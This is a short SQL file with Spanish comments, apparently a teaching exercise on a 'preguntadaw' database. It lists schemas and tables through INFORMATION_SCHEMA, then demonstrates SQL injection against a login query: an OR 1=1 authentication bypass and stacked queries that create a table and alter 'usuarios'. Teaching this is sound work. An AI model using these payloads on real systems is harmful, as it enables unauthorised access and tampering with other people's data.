/* Lista todas las bases de datos disponibles en el servidor */
SELECT schema_name FROM INFORMATION_SCHEMA.SCHEMATA;

/* Lista los nombres de todas las tablas de la base de datos 'preguntadaw' */
SELECT table_name FROM INFORMATION_SCHEMA.TABLES WHERE table_schema = 'preguntadaw';

/* Muestra la estructura (columnas y tipos de datos) de la tabla 'juego' */
SELECT column_name, data_type, is_nullable, column_default 
FROM INFORMATION_SCHEMA.COLUMNS 
WHERE table_name = 'juego' AND table_schema = 'preguntadaw';

/* Consulta estándar de login que busca coincidencia exacta de credenciales */
SELECT * FROM usuarios WHERE email = 'joseph@gmail.com' AND contrasenia = '123';

/* Inyección para saltar el login usando una condición siempre verdadera (OR 1=1) */
SELECT * FROM usuarios WHERE email = 'joseph@gmail.com' AND contrasenia = ' ' OR 1=1 #'';

/* Inyección de consulta apilada para crear una tabla nueva en la base de datos */
SELECT * FROM usuarios WHERE email = 'joseph@gmail.com' AND contrasenia = ''; CREATE TABLE intruso (id INT); #'';

/* Inyección de diseño para modificar una tabla existente añadiendo una columna */
SELECT * FROM usuarios WHERE email = 'joseph@gmail.com' AND contrasenia = ''; ALTER TABLE usuarios ADD COLUMN telefono_robado char(9); #';